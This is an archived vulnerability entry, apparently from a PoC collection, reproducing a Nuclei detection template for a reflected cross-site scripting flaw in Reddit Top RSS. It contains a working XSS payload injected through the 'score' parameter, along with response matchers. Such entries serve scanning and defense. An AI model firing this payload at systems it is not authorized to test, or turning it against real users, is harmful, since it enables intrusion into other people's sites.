---
title: 'reddittop-rss-xss: Reddit Top RSS - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Reddit Top RSS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/reddittop-rss-xss.yaml
biupoc_url: https://poc.biu.life/ti/YUVfgQmoKg07sWP4JQsC-szmAAG2V_n7fsPeRvQFQv7PcHpjzGweyL253VM_i5-IKwpxXf_Eao6Q1Y0eBHSif6CAvtF-I66Id0KV
references:
- https://github.com/johnwarne/reddit-top-rss/issues/1
- https://s4e.io/tools/reddit-top-rss-cross-site-scripting
- https://www.reddit.com/r/xss/
- https://github.com/johnwarne/reddit-top-rss
- https://cve.imfht.com/intel/551558?lang=en
- https://www.itnews.com.au/news/reddit-succumbs-then-cleans-up-from-xss-attack-157021
---

# reddittop-rss-xss: Reddit Top RSS - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YUVfgQmoKg07sWP4JQsC-szmAAG2V_n7fsPeRvQFQv7PcHpjzGweyL253VM_i5-IKwpxXf_Eao6Q1Y0eBHSif6CAvtF-I66Id0KV) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Reddit Top RSS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Reddit Top RSS contains a cross-site scripting vulnerability via the /?subreddit=news&score= parameter.

## PoC

```yaml
id: reddittop-rss-xss

info:
  name: Reddit Top RSS - Cross-Site Scripting
  author: arafatansari
  severity: high
  description: |
    Reddit Top RSS contains a cross-site scripting vulnerability via the /?subreddit=news&score= parameter.
  reference:
    - https://github.com/johnwarne/reddit-top-rss/issues/12
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 1
  tags: reddit,rss,xss,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/?subreddit=news&score=2134%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'value="2134"><script>alert(document.domain)</script>" min="0"'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100805cdb304bd134a4ee7c665867322c87b508a4adcfc15d71e6fbbc30b2c3966d022100a7392ddbf7972346ecd76fe98452cc53706a4d349ef42a8b5b33d2a31457551e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_reddittop-rss-xss-reddit-top-rss-cross-site-scripting.yaml`](../../pocs/2025/2025_reddittop-rss-xss-reddit-top-rss-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/reddittop-rss-xss.yaml
- https://github.com/johnwarne/reddit-top-rss/issues/1
- https://s4e.io/tools/reddit-top-rss-cross-site-scripting
- https://www.reddit.com/r/xss/
- https://github.com/johnwarne/reddit-top-rss
- https://cve.imfht.com/intel/551558?lang=en
- https://www.itnews.com.au/news/reddit-succumbs-then-cleans-up-from-xss-attack-157021
